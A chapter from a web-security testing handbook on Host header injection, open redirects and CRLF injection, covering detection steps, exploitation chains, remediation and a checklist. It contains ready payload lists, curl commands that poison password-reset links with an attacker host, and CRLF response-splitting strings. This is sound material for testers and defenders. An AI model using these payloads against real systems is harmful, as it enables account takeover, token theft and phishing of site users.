# 18 — Host Header Injection, Open Redirect, and CRLF Injection

> **Level:** Zero → Advanced · **Impact:** Password-reset poisoning → ATO · cached redirects → token theft · response splitting → XSS/cache poison · **CWE-20 / CWE-601 / CWE-113 / CWE-644** · **OWASP A03/A05/A07 adjacent**

---

## TL;DR

Three closely related web trust bugs:

- **Host header injection** — the app trusts the client-supplied `Host` (or `X-Forwarded-Host`, `Forwarded`, etc.) to build absolute URLs: password-reset links, email verification, canonical URLs, redirects, cache keys, routing. Classic exploit: trigger a password reset for a victim; the email contains a link to `$ATTACKER` with the valid reset token.
- **Open redirect** — a parameter controls the destination of a redirect without proper validation. Useful for phishing, OAuth token/code theft, SSRF filter bypass, and cache poisoning.
- **CRLF injection** — user input containing `\r\n` is written into an HTTP response header (or log/mail header), letting the attacker add headers or split the response entirely (`Set-Cookie`, `Location`, reflected HTML → XSS, cache poisoning).

Minimal proof: Host header reflected in a generated absolute link/email; redirect parameter goes to `$ATTACKER`; CRLF payload adds a benign header/cookie in a lab. Fix: canonical base URL from server config, strict redirect allowlists (map keys to URLs or exact-origin validation), and reject/encode CR/LF in all header-bound values.

---

## 1. First principles

### 1.1 Where the Host header comes from

In HTTP/1.1, `Host` is required and tells the server which virtual host is requested. Proxies add `X-Forwarded-Host`, `Forwarded: host=...;proto=...`, `X-Forwarded-Proto`, etc. In HTTP/2, `:authority` plays the same role. In HTTP/3, similar.

If an app calls `request.host`/`req.getHost()`/`$_SERVER['HTTP_HOST']`/`request.getServerName()` to build absolute URLs, and the edge doesn't normalize/validate it against an allowlist, the attacker controls the link host:

```python
reset_url = f"https://{request.headers['Host']}/reset?token={token}"
```

If the edge routes the request to the app even with an arbitrary `Host` (common with catch-all vhosts, IP-based routing, or when `X-Forwarded-Host` is trusted), the email/link points to `$ATTACKER`. When the victim clicks it, their browser sends the reset token to the attacker.

### 1.2 Open redirect mechanics

Redirect endpoints commonly look like:

```http
GET /redirect?url=https://app.example/home HTTP/1.1
→ 302 Location: https://app.example/home
```

Without validation, `url=https://$ATTACKER` redirects anywhere. Even with validation, **parsing mismatches** allow bypasses (prefix checks, substring checks, `@` userinfo, backslashes, encoded chars, scheme-relative URLs, CRLF).

### 1.3 CRLF mechanics

HTTP headers are separated by `\r\n` (CRLF). If user input is concatenated into a header value without sanitizing `\r`/`\n`:

```http
GET /set-lang?lang=en%0d%0aSet-Cookie:%20admin=1 HTTP/1.1
→ Location: /?lang=en
             (blank)
             Set-Cookie: admin=1
```

Modern servers/frameworks often reject CR/LF in header values, but older/custom code, response-splitting edge cases, proxy normalization gaps, and `X-Forwarded-*` header injection remain. CRLF can also inject into email headers (mail injection) and logs (log forging) when user input reaches those sinks.

---

## 2. Where it lives

| Bug | Surface | Typical parameter/header |
|---|---|---|
| Host header injection | Password reset / email verification links | `Host`, `X-Forwarded-Host`, `Forwarded`, `X-Forwarded-Server`, `X-Forwarded-Proto` |
| Host header injection | Canonical URLs, `og:url`, sitemap, absolute asset URLs | `Host`, `X-Forwarded-*` |
| Host header injection | Routing/vhost, cache keys, allowlists | `Host`, absolute-form request target |
| Host header injection | SSRF to internal vhosts via proxy | `Host` |
| Open redirect | Login/logout `next`, `return`, `redirect`, `url`, `callback`, `continue`, `dest`, `target`, `r`, `u` | Query/body/path |
| Open redirect | OAuth `redirect_uri`, `post_logout_redirect_uri`, social login callback | Query |
| Open redirect | URL preview, link shortener, share/redirect endpoints | Path/query |
| CRLF | Response headers built from input (`Location`, `Set-Cookie`, custom headers) | `lang`, `url`, `redirect`, filename, header echo |
| CRLF | Header forwarding / proxy trust (`X-Forwarded-Host` with CRLF in H2/H1) | Headers |
| CRLF | Email headers (to/subject/from custom fields), logs | contact forms, invite emails, logging |
| CRLF | HTTP/1.1 request splitting via proxy/H2 downgrade | See [16](16-request-smuggling.md) |

---

## 3. Detection ladder

### Level 0 — Baseline

- For redirect candidates, capture a normal redirect and inspect `Location`.
- For Host candidates, trigger an email/link generation (password reset for your own account, email verification, invite) and inspect the link and HTTP response.
- For CRLF candidates, find endpoints that reflect input into headers: redirects (`Location`), cookies (`Set-Cookie`), content-disposition filenames, cache headers, `X-*` headers.

### Level 1 — Host header probes (own account/lab)

Send requests with modified host headers and inspect:

1. Direct response bodies, `Location`, generated URLs, canonical/`og:url` tags.
2. Email content sent to **your own** mailbox (password reset). Never trigger resets for accounts you don't own.

```bash
# Direct Host header (only if scope allows; edge may reject)
curl -sk -D - "https://$TARGET/password/forgot" \
  -H "Host: $COLLAB" \
  --data "email=your-test@example.com"

# Forwarded headers
curl -sk -D - "https://$TARGET/password/forgot" \
  -H "X-Forwarded-Host: $COLLAB" \
  -H "X-Forwarded-Proto: https" \
  --data "email=your-test@example.com"

curl -sk -D - "https://$TARGET/password/forgot" \
  -H "Forwarded: host=$COLLAB;proto=https" \
  --data "email=your-test@example.com"
```

Also try: `X-Forwarded-Server: $COLLAB`, `X-HTTP-Host-Override`, `X-Host`, `X-Forwarded-For` (rare), duplicate `Host` headers (keep both in Burp/raw), absolute-form request line `GET https://$COLLAB/password/forgot HTTP/1.1` with `Host: $TARGET`, and `Host: $TARGET@$COLLAB`/`Host: $COLLAB#$TARGET` parsing tricks.

**Reading the email:** use a mailbox you control. If the reset link host is `$COLLAB`/attacker-controlled and the token is valid, you have reset poisoning. Confirm the token works by completing reset on your own account (then revert password).

### Level 2 — Open redirect detection

Collect candidate params from links/JS/redirects. Test:

```text
https://$ATTACKER
//$ATTACKER
http://$ATTACKER
https://$ATTACKER/
/$ATTACKER
\$ATTACKER
https://$TARGET@$ATTACKER
https://$TARGET.$ATTACKER
https://sub.$TARGET (only if you control a subdomain's DNS; verify scope)
https://$TARGET%2f@$ATTACKER
https://$TARGET%5c@$ATTACKER
https://$ATTACKER%2f..%2f$TARGET (path/host parser confusion)
//$ATTACKER/%2e%2e/
https:%2f%2f$ATTACKER
https:/%2f$ATTACKER
javascript:alert(document.domain)   (only if reflected and executable; usually blocked)
data:text/html,...                 (rare in Location)
```

Also test `next`, `return`, `redirect`, `redirect_uri`, `url`, `callback`, `continue`, `dest`, `target`, `r`, `u`, `to`, `link`, `goto`, `out`, `view`, `forward`, `checkout_url`, `return_to`, `returnUrl`, `return_path`, `redirect_to`, `redirectUrl`, `success_url`, `cancel_url`.

Determine redirect behavior: 301/302/303/307/308 `Location`, meta refresh, JavaScript `location`, form action, or server-side follow (SSRF context). A redirect to `$ATTACKER` is only a finding if it's actually an open redirect (not a safe intermediary page); check the final `Location`.

### Level 3 — CRLF probes (labs/authorized only; avoid splitting shared caches)

Inject CRLF in parameters that reach headers:

```text
%0d%0aX-Injected: crlf7f3a
%0aX-Injected: crlf7f3a
%0d%0aSet-Cookie: crlf7f3a=1
%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK...
```

Test with safe marker headers (`X-Injected`) first. Use Burp Repeater's raw response view; browsers/curl may normalize. Check whether the injected header appears on its own line in the raw response. Variants: double-encoded `%250d%250a`, Unicode line separators rarely work in HTTP, mixed `\r` or `\n` only, header value in JSON/XML rendered into email headers, `Content-Disposition` filename.

### Level 4 — Parser/validation bypasses for open redirect

When direct external URLs are blocked, test validator logic mismatches:

| Validator behavior | Bypass ideas |
|---|---|
| `startsWith("/")` | `//$ATTACKER` (protocol-relative), `/\$ATTACKER` (backslash normalized by browsers), `/%5c$ATTACKER`, `/%2f%2f$ATTACKER` |
| `startsWith("https://$TARGET")` | `https://$TARGET.$ATTACKER`, `https://$TARGET@$ATTACKER`, `https://$TARGET%40$ATTACKER` |
| `endsWith("$TARGET")` | `https://$ATTACKER/?x=$TARGET`, `https://$ATTACKER#$TARGET`, `https://$ATTACKER?$TARGET` |
| `includes("$TARGET")` | `https://$ATTACKER/$TARGET`, `https://$ATTACKER?$TARGET` |
| URL host allowlist after `urlparse` | Unicode/IDN tricks, trailing dot, case, userinfo `@`, backslash `\` parsed as `/` by browsers (`https://$TARGET\@$ATTACKER`), whitespace/control chars (`%09`, `%00`), scheme-relative |
| Only allows relative paths | `//$ATTACKER`, `/\$ATTACKER`, `/%5c$ATTACKER`, `/%2f%2f$ATTACKER`, leading control/whitespace before `//$ATTACKER` (e.g., `%09/%09/$ATTACKER`), dot-segment variants (`/..//$ATTACKER`); verify in the actual browser |
| Blocks `http://`/`https://` strings | Case (`HtTpS://`), encoding, scheme-relative, backslash, whitespace, comments (`https://$ATTACKER#@$TARGET`) |
| Validates first URL only | Duplicate params (`url=good&url=evil`), arrays, JSON/body vs query, path/query/HPP |
| Blocks direct external but follows nested redirect | Use an allowlisted endpoint that redirects (`/login?next=//$ATTACKER`) or an open redirect on the target itself |

Always verify where the browser actually lands (`Location` chain, JS navigation); server-side validators and browser URL parsers differ.

### Level 5 — Host header parsing edge cases

- `Host: $TARGET@$COLLAB`, `Host: $COLLAB#$TARGET`, `Host: $COLLAB:$TARGET`, `Host: $COLLAB.` (trailing dot), `Host: $COLLAB%00.$TARGET` (if accepted).
- Duplicate `Host` headers (first vs last wins at proxy vs app).
- `X-Forwarded-Host: good.com, $COLLAB` (proxy appends; app might trust first/last).
- Absolute-form request target and `:authority` in H2 (may differ from `Host` header).
- Case/whitespace/underscores in host; IDN/punycode.

---

## 4. Exploitation ladder

### 4.1 Password reset poisoning → account takeover (own account proof)

1. Request a password reset for **your own test account** with `Host`/`X-Forwarded-Host` set to `$COLLAB`.
2. Check your email: reset link points to `https://$COLLAB/reset?token=...` (or similar).
3. The token is valid for your account. In a real attack, the victim would click and the attacker would receive the token. For proof, you don't need to target another user: the email itself with attacker-controlled link + valid token is sufficient evidence; optionally complete the reset for your own account to prove the token works, then change password back. If you have a second test account, trigger reset for account B and confirm the link host and token validity; show steps but don't target real users.
4. Impact: ATO for any user whose email you can trigger a reset for. Severity: high/critical.

Note: Some apps only use `Host` for certain links (verification/invite/email change). Test all email-generating features with your own accounts.

### 4.2 Cached Host-header poisoning → mass redirect / XSS

- If a cacheable response reflects `Host`/`X-Forwarded-Host` (e.g., redirect, canonical link, JS config) **and** the header isn't in the cache key, poison the cache for all users ([17](17-cache-poisoning-deception.md)). Test in lab/coordinated scope only; never poison real URLs with harmful payloads.
- Example: an app builds a redirect to `https://{Host}/login`; poison the cache for `/` or an asset with `Host: $ATTACKER` → cached redirect sends all users to attacker.
- If reflected unescaped in HTML/JS, may yield stored XSS for all users.

### 4.3 Host header and SSRF / routing

- Some reverse proxies route based on `Host`: setting `Host: internal-admin` may reach an internal vhost, or changing `Host` may bypass vhost-based access rules. Test in authorized scope only.
- Absolute-form URL (`GET http://internal-host/ HTTP/1.1`) with proxy/forward proxy misconfig can enable SSRF ([06](06-ssrf.md)).
- Password reset Host poisoning can also be used for **cache poisoning** of reset pages or token leakage to attacker through links/Referer.

### 4.4 Open redirect exploitation

- **Phishing:** link to trusted domain that redirects to attacker site — higher click-through and can bypass email link scanners/allowlists.
- **OAuth token/code theft:** if `redirect_uri` validation allows an open redirect, steal authorization codes/tokens ([14](14-auth-session-jwt-oauth-saml.md)). Chain: `/oauth/authorize?...&redirect_uri=https://app.example/cb?next=//$ATTACKER` → code delivered to callback then redirected to attacker (depends on app using `next` after code exchange/redirect).
- **SSRF filter bypass:** SSRF protections that allowlist `$TARGET` may follow redirects to internal hosts ([06](06-ssrf.md), [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md)).
- **XSS via `javascript:`** if redirect target is used in `Location` and browser executes (modern browsers generally don't execute `javascript:` in Location; test in lab) or if parameter lands in HTML/JS context.
- **Referrer/token leakage:** redirect page may include tokens in URL; open redirect sends them to `$ATTACKER` via `Referer` or direct query forwarding.
- **Login/logout redirect (`next`):** post-login redirect to external site may leak tokens in URL fragment/query or facilitate login CSRF; test with your own account.
- **Cache poisoning:** cached open redirect (if cacheable) makes all users redirect; test in lab.
- **Bypass allowlists:** many apps allow specific external domains (e.g., partner sites); check for open redirects on those allowed domains or path confusion.

### 4.5 CRLF exploitation

- **Header injection:** add `Set-Cookie` (session fixation, or a privilege cookie if the app trusts a client-supplied cookie), `X-XSS-Protection` (legacy; rarely useful), `Content-Security-Policy` (weaken or replace CSP), `Location` (redirect), `Cache-Control` (cache poisoning), `Access-Control-Allow-Origin` (CORS impact when reflected on credentialed responses).
- **Response splitting:** inject `\r\n\r\nHTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<script>...` to create a second response with XSS; modern servers usually block CRLF in header values, but proxies/apps may not. Test only in labs/authorized with cache-buster; response splitting can poison shared connections/caches.
- **Session fixation via CRLF:** inject `Set-Cookie: session=attacker-chosen` on a response; if app later authenticates that session or accepts known IDs, fixation.
- **Cache poisoning via CRLF:** injected headers (`Cache-Control`, `Content-Type`, `Location`) can change how caches store/serve the response; use unique URL, lab/coordinated.
- **Email header injection:** newline in email address/subject/name can add `Bcc:`/`Cc:` headers or alter email content/links. Test only with your own addresses; do not spam. Check contact forms, invites, share features.
- **Log injection:** `\r\n` in input logged to files can forge log lines or, if logs are rendered/admin-viewed, cause XSS or further injection (LFI log poisoning, [08](08-lfi-rfi-traversal.md)).

---

## 5. Payloads and contexts

### 5.1 Host header values

```text
Host: $COLLAB
Host: $ATTACKER
Host: $TARGET.$ATTACKER
Host: $TARGET@$ATTACKER
Host: $ATTACKER#$TARGET
Host: $ATTACKER:$TARGET
Host: $ATTACKER.
X-Forwarded-Host: $COLLAB
X-Forwarded-Host: $COLLAB, $TARGET
X-Forwarded-Host: $TARGET, $COLLAB
X-Forwarded-Server: $COLLAB
X-Forwarded-Proto: http
X-Forwarded-Scheme: http
Forwarded: for=127.0.0.1;host=$COLLAB;proto=https
X-Original-URL: https://$COLLAB/
X-Rewrite-URL: https://$COLLAB/
```

### 5.2 Open redirect payload list

```text
https://$ATTACKER
http://$ATTACKER
//$ATTACKER
////$ATTACKER
https://$ATTACKER/
https://$TARGET@$ATTACKER
https://$TARGET%40$ATTACKER
https://$TARGET.$ATTACKER
https://$ATTACKER?$TARGET
https://$ATTACKER#$TARGET
https://$ATTACKER%23$TARGET
https://$TARGET%2f@$ATTACKER
https://$TARGET%5c@$ATTACKER
https://$TARGET\@$ATTACKER
/\$ATTACKER
\/$ATTACKER
/%5c$ATTACKER
/%2f%2f$ATTACKER
/%2f/$ATTACKER
//$ATTACKER/%2e%2e
http:%2f%2f$ATTACKER
https:/%2f$ATTACKER
//$ATTACKER/%09/$TARGET
javascript:alert(document.domain)
data:text/html,<script>alert(document.domain)</script>
```

### 5.3 CRLF payloads (URL-encoded)

```text
%0d%0aX-Injected:%20crlf7f3a
%0aX-Injected:%20crlf7f3a
%0d%0aSet-Cookie:%20crlf7f3a=1;%20Path=/
%0d%0aLocation:%20https://$ATTACKER
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
%250d%250aX-Injected:%20crlf7f3a
%0d%0aBcc:%20your-test@example.com
```

### 5.4 Where to look for candidate params

- Login/SSO/logout links (`next`, `return`, `redirect_uri`, `RelayState`), short links, email tracking links, `/out?url=`, `/link?to=`, download/redirect after actions, 404 redirect, language switcher (`?lang=`), theme/mobile switcher.
- Password reset / invite / email-change forms (all header variants).
- APIs returning `Location`/`callback_url`, webhook validation, avatar URL fetch, RSS import.
- Response headers generated from query params: `Content-Disposition` filename, `lang`, `redirect`, `url`, `callback`.

---

## 6. Bypass matrix

| Defense | What it blocks | Bypass idea |
|---|---|---|
| Exact `Host` allowlist | Arbitrary Host | Test `X-Forwarded-Host`/`Forwarded` trusted by app but not validated; duplicate headers; absolute-form; `Host` with port/trailing dot/case; proxy routing mismatches |
| Strip `X-Forwarded-Host` at proxy | That header | `Forwarded`, `X-Forwarded-Server`, `X-Original-URL`, `X-Rewrite-URL`, `X-Host`, custom headers used by framework (`X-Forwarded-Prefix`, `X-Forwarded-Port`) |
| Reset links use config URL | Host poisoning | Look for other links/features still using Host (invites, email change, verification, absolute asset URLs) |
| Redirect allowlist exact domains | External URLs | Find open redirect on allowed domain; subdomain takeover; path traversal on allowed host; OAuth `redirect_uri` path confusion; `@`/backslash/encoding quirks |
| `startsWith("/")` | Absolute URLs | `//$ATTACKER`, `/\$ATTACKER`, `/%09/$ATTACKER` (browser parsing) |
| `startsWith("https://$TARGET")` | External URLs | `https://$TARGET.$ATTACKER`, `https://$TARGET@$ATTACKER` |
| `endsWith("$TARGET")` | External URLs | `https://$ATTACKER?$TARGET`, `https://$ATTACKER#$TARGET` |
| Blocks `http(s)://` text | Obvious URLs | `//$ATTACKER`, `\\$ATTACKER`, encoded schemes, mixed case, whitespace/control chars, `https:%2f%2f` |
| URL parser allowlist | Parsing mismatch | Backslash vs slash confusion (`https://$TARGET\@$ATTACKER`), userinfo, IDN/trailing dot, `%00`, unusual whitespace (`%09`, `%0a` might truncate/parse differently) |
| Blocks CRLF in headers | CRLF injection | Single `%0a`/`%0d`, double-encoding `%250d%250a`, Unicode normalization, header folding, CRLF in a different sink (request line via proxy, H2 pseudo-header, log/email) |
| Modern framework CRLF validation | Header splitting | Check custom response builders/proxies/older endpoints; second-order (stored filename later put in header); header injection via upstream header forwarded by proxy |
| Redirect intermediate warning page | Direct redirect | Check whether page includes a clickable link/JS redirect; token/referrer leakage; sometimes still acceptable as open redirect if auto/one-click; browsers may follow meta refresh |

---

## 7. Edge cases and research notes

- **Trusted proxy chain:** apps often trust `X-Forwarded-Host` only from internal proxies (e.g., when `X-Forwarded-For` is internal). If you can spoof `X-Forwarded-For: 127.0.0.1` (or the proxy appends headers in a way that makes the app trust attacker values), Host injection may bypass validation. Test whether `X-Forwarded-For` changes trust; only in scope.
- **Duplicate headers:** different components choose first vs last `Host`/`X-Forwarded-Host`/`Content-Length`; use Burp raw editor to send duplicates. H2 may reject duplicate `:authority`.
- **Absolute-form request target:** `GET https://$COLLAB/path HTTP/1.1` with `Host: $TARGET`; reverse proxies may route/fetch differently.
- **Email link scanners:** some scanners visit links and may leak tokens to attacker when Host is poisoned; proof doesn't require waiting for scanner.
- **OAuth redirect_uri:** open redirect on the client's redirect URI path can steal authorization codes. Check exact-match vs prefix and whether an open redirect exists on the allowed callback host (often via `next`/`redirect` inside the callback flow).
- **JavaScript-driven redirects:** parameter inserted into `location.href`/`window.location`; XSS possible if `javascript:` or HTML injection allowed; otherwise open redirect.
- **CRLF in H2/H3:** `\r\n` in header values should be rejected; downgrade to H1 at proxies can create splitting. See [16](16-request-smuggling.md) and research on H2 CRLF.
- **Response splitting via `Content-Disposition` filename:** user-controlled filename in header; CRLF can inject headers/body in legacy stacks; also XSS via filename if HTML-escaped incorrectly.
- **Cache interaction:** if a password-reset or account page builds its URLs/links from `Host`/`X-Forwarded-Host` and is cacheable, poisoning the cache can leak tokens or redirect victims; test in a lab with cache-buster URLs. For open-redirect cache poisoning, see [17](17-cache-poisoning-deception.md).
- **SSRF via Host:** internal virtual hosts discoverable by changing Host through SSRF/absolute-form requests. Reached host must be in scope to interact.
- **False positives:** Many apps reflect `Host` in absolute URLs but the edge rejects arbitrary Host or the link is never used for security-sensitive flows. Prove impact with an actual email/link/token or cached response.

---

## 8. Chains

| Primitive | Next link | Impact |
|---|---|---|
| Host header injection in reset link | Email with token to `$ATTACKER` | Account takeover ([chains/08-auth-bypass-to-admin.md](../chains/08-auth-bypass-to-admin.md)) |
| Host header injection in verification/invite link | Token theft | Account verification bypass / ATO |
| Host header + cache | Cached redirect/canonical/XSS | Mass redirect/XSS ([17](17-cache-poisoning-deception.md)) |
| Open redirect | OAuth redirect_uri chain / code theft | Account takeover ([14](14-auth-session-jwt-oauth-saml.md)) |
| Open redirect | SSRF allowlist bypass/follow redirects | Internal access ([chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md)) |
| Open redirect | Phishing from trusted domain | Credential theft |
| CRLF header injection | `Set-Cookie` fixation, `Location`, CSP weakening, cache headers | Session fixation, XSS, cache poisoning |
| CRLF response splitting | Reflected response with attacker HTML | XSS for victim/cache |
| CRLF email headers | Bcc/spam/content manipulation | Abuse, phishing (test only own addresses) |
| CRLF log injection | Forge log entries / log poisoning | LFI-to-RCE chain ([chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md)) |

Related: [16 Request smuggling](16-request-smuggling.md), [17 Cache poisoning/deception](17-cache-poisoning-deception.md), [06 SSRF](06-ssrf.md), [14 Auth/JWT/OAuth/SAML](14-auth-session-jwt-oauth-saml.md).

---

## 9. Real-world patterns

1. **Password reset poisoning via Host header** is a recurring bug bounty critical. Even apps that validate `Host` on the main domain often forget `X-Forwarded-Host` or alternate email templates. Always test reset, invite, email-change, and verification flows with your own accounts.
2. **Open redirects in OAuth `redirect_uri` chains** are high-impact: an open redirect on an allowlisted domain lets attackers steal authorization codes/tokens. Check subdomains, path-based redirects, and `next` params.
3. **CRLF in response headers** is rarer in modern frameworks but persists in custom header builders, proxies, legacy apps, and through header-forwarding (`X-Forwarded-Host` with CRLF in H2→H1 downgrades). Test safe marker headers first.
4. **Host header routing:** internal admin panels/vhosts accessible by setting `Host` to internal names; pair with SSRF or direct proxy access; only follow in-scope hosts.
5. **Absolute URL generation** in password reset emails, invite links, sitemaps, RSS feeds, and API responses (HATEOAS links) is the main Host injection surface. Modern frameworks have `trustedHosts`/`allowedHosts` settings — check if enabled and whether proxy headers bypass them.
6. **CRLF + cache** can poison caches if headers like `Content-Type`/`Location`/`Cache-Control` are injected; use unique URLs and coordinate before testing live caches.
7. **Unicode/IDN and parser differentials** are common open-redirect bypasses: Unicode/ideographic dot variants, backslash/slash confusion, `%09`, `%00`, and userinfo tricks. Validate candidates with the actual browser and the server-side validator in labs.

---

## 10. Tooling

- **Burp Suite** (Repeater/Intruder, raw editor for duplicate headers/CRLF, **Param Miner** for unkeyed headers/Host injection, Collaborator for email/link callbacks).
- **curl** with `-H`, `--path-as-is`, raw request via `nc`/Burp for duplicate headers.
- **Open redirect scanners/fuzz lists:** PayloadsAllTheThings "Open Redirect", `SecLists` open redirect payloads; automate with `ffuf`/Burp Intruder on candidate params but verify in browser.
- **Host header injection lists:** PayloadsAllTheThings "Host Header Injection", HackTricks; custom scripts to trigger reset emails and parse links (use only your own mailboxes/accounts).
- **CRLF:** manual Burp raw-response inspection is the most reliable method. `curl` may hide raw headers, so use Burp Repeater or `nc` for raw output. Scanner tools such as `crlfuzz` are noisy and may trigger WAF/IPS; use them only in a lab or with explicit authorization.
- **Lab:** PortSwigger Web Security Academy labs on host header poisoning, open redirect, CRLF injection, response splitting; local Node/PHP/Java apps to see parser behavior.

---

## 11. Remediation

### Host header

1. **Never trust client-supplied Host/forwarded headers for security-sensitive URLs.** Configure a canonical base URL (`APP_URL`, `PUBLIC_ORIGIN`) server-side and use it for password reset, email verification, invite links, canonical URLs, redirects, and asset URLs.
2. **Validate `Host` against an exact allowlist** at the edge and app layer (including port if needed), and strip/ignore untrusted `X-Forwarded-Host`/`Forwarded` headers unless from a trusted proxy. Configure framework trusted hosts/proxies explicitly (`ALLOWED_HOSTS`, `trustedHosts`, `ForwardedHeadersOptions`, etc.).
3. **Be careful with proxy header trust:** only trust `X-Forwarded-*` from known proxy IPs; overwrite (not append) client-supplied values; ensure edge normalizes headers before origin.

### Open redirect

1. **Avoid user-controlled redirect destinations.** Prefer mapping an opaque key/ID to a server-side URL table (`/go?to=profile` → map to known routes).
2. If arbitrary URLs are needed, **parse with a robust URL library** and require: scheme `https` (or allowed), host exactly equals an allowlisted host, and no userinfo/weirdness. Compare parsed components, not raw strings; encode output. Reject on any parse error.
3. **Relative-only redirects:** allow only paths starting with single `/` and not `//` or `/\`; strip/reject control chars; use framework helpers that validate local URLs.
4. **Warn page for external redirects** (defense-in-depth) and disallow `javascript:`/`data:` schemes.
5. **OAuth `redirect_uri`:** exact string match against registered URIs; no wildcard; validate at both authorize and token endpoints; disallow open redirects on callback hosts.

### CRLF

1. **Never concatenate user input into response headers.** Use framework APIs that set headers safely; for values in headers, strip/reject `\r`, `\n`, and control characters (`%00`, `%0b`, `%0c`, etc.).
2. **Validate/normalize redirects, filenames, language codes** with allowlists before using them anywhere near headers.
3. **Sanitize email headers:** use library functions that encode/strip CRLF in addresses/subjects; reject emails with CR/LF; disable header injection in contact/invite forms.
4. **Logging:** encode newlines in user-controlled log fields or use structured logging (`json`) to prevent log forging.
5. **Modern servers:** keep them updated; configure to reject invalid header characters and response splitting; use HTTP/2 end-to-end where possible.

### Defense in depth

- Security headers: `Content-Security-Policy`, `Referrer-Policy: strict-origin-when-cross-origin` (reduces token leakage via Referer), `X-Content-Type-Options: nosniff`.
- Cache rules: don't cache responses with reflected Host/headers or authenticated content; correct `Vary`/`Cache-Control` ([17](17-cache-poisoning-deception.md)).
- Monitor reset-email link hosts/domains, unexpected `Host` values, `/redirect` abuse, 3xx spikes, CRLF-like patterns in parameters, and email sending anomalies.
- Tests: unit/integration tests asserting reset links always use configured origin even with spoofed Host/forwarded headers; open redirect fuzz tests; header injection tests.

---

## 12. Checklist

- [ ] Enumerated absolute-URL flows: password reset, email verification, invites, email change, notifications, canonical/og URLs, API HATEOAS links, sitemaps
- [ ] Tested `Host`, `X-Forwarded-Host`, `Forwarded`, `X-Forwarded-Proto/Server/Port`, duplicate headers, absolute-form requests, port/trailing-dot/userinfo variants on own accounts
- [ ] Verified generated emails/links for attacker-controlled host; confirmed token validity on own test account
- [ ] Enumerated redirect params/endpoints (login/logout `next`, OAuth `redirect_uri`, post-logout, short links, language switcher, etc.)
- [ ] Tested external URLs, protocol-relative, backslash, userinfo, encoding, prefix/suffix, parser-differential payloads; verified browser final destination
- [ ] Assessed OAuth redirect_uri chain and SSRF filter bypass impact where in scope
- [ ] Tested CRLF `%0d%0a` and variants in header-bound inputs with safe marker headers; inspected raw responses
- [ ] Tested response splitting/Set-Cookie/Location/Content-Disposition/email header injection only in labs or with explicit permission; did not affect users/caches
- [ ] Checked Host/redirect CRLF interaction with caches; used unique URLs/no cache poisoning of real users
- [ ] Minimal proof on own accounts/data; redacted; cleaned up test changes
- [ ] Report includes raw request/response, link or redirect proof, root cause, impact, and config/library-level fix

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — Host header attack labs (password reset poisoning, Host header routing/SSRF via absolute URLs, cache poisoning via Host header), open redirect labs, CRLF injection labs, response splitting.
- **OWASP** — Unvalidated Redirects and Forwards Cheat Sheet, Host Header Injection guidance, HTTP Response Splitting/CRLF Injection, WSTG-CLNT/ATHN, CWE-601, CWE-113, CWE-644, CWE-20.
- **PayloadsAllTheThings** — Open Redirect, Host Header Injection, CRLF Injection; **HackTricks** — Host header attacks, open redirect, CRLF.
- **PortSwigger Research** — "Host header attacks" / password reset poisoning write-ups, cache poisoning research ([17](17-cache-poisoning-deception.md)).
- **RFC 9110/9112** (HTTP semantics/message syntax), **WHATWG URL Standard** (browser URL parsing differences relevant to open-redirect bypasses).
- Local labs: custom Flask/Express apps generating reset links from Host, redirect endpoints with various validators, raw header builders for CRLF.

**Next:** [19 Prototype pollution and advanced client-side](19-prototype-pollution-client-side.md) · [17 Cache poisoning/deception](17-cache-poisoning-deception.md) · [Chains: auth bypass → admin](../chains/08-auth-bypass-to-admin.md) · [Payload card: header/cache/smuggling](../payloads/header-cache-smuggling.md)
